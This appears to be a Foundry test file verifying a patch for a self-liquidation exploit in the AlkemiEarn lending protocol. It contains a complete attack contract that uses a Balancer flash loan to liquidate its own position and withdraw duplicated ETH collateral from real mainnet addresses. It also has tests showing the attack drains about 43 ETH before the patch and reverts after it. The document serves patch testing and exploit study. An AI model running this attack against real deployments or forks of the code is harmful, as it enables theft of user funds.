// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the AlkemiEarn (Mar 2026) self-liquidation storage-aliasing exploit.
//
// The fix (patch/fix.diff): liquidateBorrow() requires targetAccount != msg.sender, so the
// borrower's and the liquidator's `Balance storage` collateral pointers are never the same slot.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. It is etched over the AlkemiEarnPublic implementation behind the proxy.
//
// Run: _shared/run_poc.sh 2026-03-AlkemiEarn_exp -vv

interface IWETH9 {
    function deposit() external payable;
    function withdraw(uint256) external;
    function transfer(address, uint256) external returns (bool);
}

interface IBalancerVaultFlash {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface IAlkemi {
    function supply(address token, uint256 amount) external payable;
    function borrow(address token, uint256 amount) external;
    function getBorrowBalance(address user, address token) external view returns (uint256);
    function getSupplyBalance(address user, address token) external view returns (uint256);
    function liquidateBorrow(address borrower, address borrow, address collateral, uint256 amountClose)
        external
        payable;
    function withdraw(address token, uint256 amount) external;
}

address constant ALKEMI = 0x4822D9172e5b76b9Db37B75f5552F9988F98a888; // proxy
address constant ALKEMI_IMPL = 0x85A948Fd70B2b415bdA93324581fb5FfF1293DF7; // AlkemiEarnPublic
address constant AWETH = 0x8125afd067094cD573255f82795339b9fe2A40ab;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

/// The DeFiHackLabs attack from test/AlkemiEarn_exp.sol (same calls, same amounts).
contract AlkemiAttacker {
    address attacker;

    function attack() public {
        attacker = msg.sender;
        address[] memory tokens = new address[](1);
        tokens[0] = WETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 51 ether;
        IBalancerVaultFlash(BALANCER).flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory feeAmounts, bytes memory)
        external
    {
        IWETH9(WETH).withdraw(amounts[0]);
        IAlkemi(ALKEMI).supply{value: 50 ether}(AWETH, 50 ether);
        IAlkemi(ALKEMI).borrow(AWETH, 39.5 ether);
        uint256 amount = IAlkemi(ALKEMI).getBorrowBalance(address(this), AWETH);
        IAlkemi(ALKEMI).liquidateBorrow{value: amount}(address(this), AWETH, AWETH, amount);
        IAlkemi(ALKEMI).withdraw(AWETH, type(uint256).max);
        IWETH9(WETH).deposit{value: 51 ether}();
        IWETH9(WETH).transfer(BALANCER, amounts[0] + feeAmounts[0]);
        (bool ok,) = attacker.call{value: address(this).balance}("");
        require(ok, "eth send");
    }

    receive() external payable {}
}

contract AlkemiEarnPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x85a948fd70b2b415bda93324581fb5fff1293df7.hex";
    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 24626979 - 1);
        vm.label(ALKEMI, "AlkemiEarn proxy");
        vm.label(ALKEMI_IMPL, "AlkemiEarnPublic");
    }

    function _applyPatch() internal {
        vm.etch(ALKEMI_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The fork state already holds code at this test's first CREATE address (the PoC's own
    /// testExploit hits CreateCollision there), so the attacker is deployed with CREATE2.
    function _deployAttacker() internal returns (AlkemiAttacker) {
        return new AlkemiAttacker{salt: bytes32(uint256(0xa1ce))}();
    }

    /// AlkemiEarn's ETH market cash is the native ETH held by the AlkemiWETH (aWETH) wrapper.
    function _marketCash() internal view returns (uint256) {
        return AWETH.balance;
    }

    /// Control: the unpatched implementation pays out the duplicated collateral.
    function test_vulnerable_selfLiquidationDrainsMarket() public {
        uint256 cashBefore = _marketCash();
        AlkemiAttacker a = _deployAttacker();
        vm.prank(attacker);
        a.attack();
        emit log_named_decimal_uint("vulnerable: attacker profit (ETH)", attacker.balance, 18);
        emit log_named_decimal_uint("vulnerable: aWETH market cash lost", cashBefore - _marketCash(), 18);
        assertEq(attacker.balance, 43.45395 ether, "attacker keeps 43.45395 ETH");
        assertEq(cashBefore - _marketCash(), 43.45395 ether, "market loses the same amount");
    }

    /// The patched implementation: the same attack reverts at the self-liquidation, nothing leaves the market.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 cashBefore = _marketCash();
        AlkemiAttacker a = _deployAttacker();
        vm.prank(attacker);
        vm.expectRevert(bytes(""));
        a.attack();
        emit log_named_decimal_uint("patched: attacker profit (ETH)", attacker.balance, 18);
        emit log_named_decimal_uint("patched: aWETH market cash before", cashBefore, 18);
        emit log_named_decimal_uint("patched: aWETH market cash after", _marketCash(), 18);
        assertEq(attacker.balance, 0, "attacker gains nothing");
        assertEq(_marketCash(), cashBefore, "market cash unchanged");
        assertEq(IAlkemi(ALKEMI).getSupplyBalance(address(a), AWETH), 0, "no supply credited");
        assertEq(IAlkemi(ALKEMI).getBorrowBalance(address(a), AWETH), 0, "no debt left behind");
    }

    /// The patch blocks self-liquidation directly too, even outside a flash loan, and refunds the ETH.
    function test_patched_directSelfLiquidationReverts() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 100 ether);
        vm.startPrank(alice);
        IAlkemi(ALKEMI).supply{value: 50 ether}(AWETH, 50 ether);
        IAlkemi(ALKEMI).borrow(AWETH, 39.5 ether);
        uint256 debt = IAlkemi(ALKEMI).getBorrowBalance(alice, AWETH);
        uint256 ethBefore = alice.balance;
        vm.expectRevert(bytes(""));
        IAlkemi(ALKEMI).liquidateBorrow{value: debt}(alice, AWETH, AWETH, debt);
        vm.stopPrank();
        assertEq(alice.balance, ethBefore, "sent ETH refunded by the revert");
        assertEq(IAlkemi(ALKEMI).getSupplyBalance(alice, AWETH), 50 ether, "supply unchanged");
        assertEq(IAlkemi(ALKEMI).getBorrowBalance(alice, AWETH), debt, "debt unchanged");
    }

    /// Liquidation by a different account still works and MOVES collateral: the borrower loses exactly
    /// what the liquidator gains, so the total supply credited for the two accounts stays 50 ETH.
    function test_patched_thirdPartyLiquidationMovesCollateral() public {
        _applyPatch();
        address borrower = makeAddr("borrower");
        address liquidator = makeAddr("liquidator");
        vm.deal(borrower, 50 ether);
        vm.deal(liquidator, 50 ether);

        vm.startPrank(borrower);
        IAlkemi(ALKEMI).supply{value: 50 ether}(AWETH, 50 ether);
        IAlkemi(ALKEMI).borrow(AWETH, 39.5 ether);
        vm.stopPrank();
        uint256 debt = IAlkemi(ALKEMI).getBorrowBalance(borrower, AWETH);

        vm.prank(liquidator);
        IAlkemi(ALKEMI).liquidateBorrow{value: debt}(borrower, AWETH, AWETH, debt);

        uint256 borrowerSupply = IAlkemi(ALKEMI).getSupplyBalance(borrower, AWETH);
        uint256 liquidatorSupply = IAlkemi(ALKEMI).getSupplyBalance(liquidator, AWETH);
        emit log_named_decimal_uint("patched: debt repaid by liquidator", debt, 18);
        emit log_named_decimal_uint("patched: borrower supply after", borrowerSupply, 18);
        emit log_named_decimal_uint("patched: liquidator supply after (seized)", liquidatorSupply, 18);
        assertEq(IAlkemi(ALKEMI).getBorrowBalance(borrower, AWETH), 0, "debt closed");
        assertEq(liquidatorSupply, (debt * 110) / 100, "liquidator seizes repaid amount + 10%");
        assertEq(borrowerSupply + liquidatorSupply, 50 ether, "collateral moved, not duplicated");

        // The liquidator can withdraw what it seized.
        uint256 before = liquidator.balance;
        vm.prank(liquidator);
        IAlkemi(ALKEMI).withdraw(AWETH, type(uint256).max);
        assertEq(liquidator.balance - before, liquidatorSupply, "seized collateral withdrawable");
    }
}
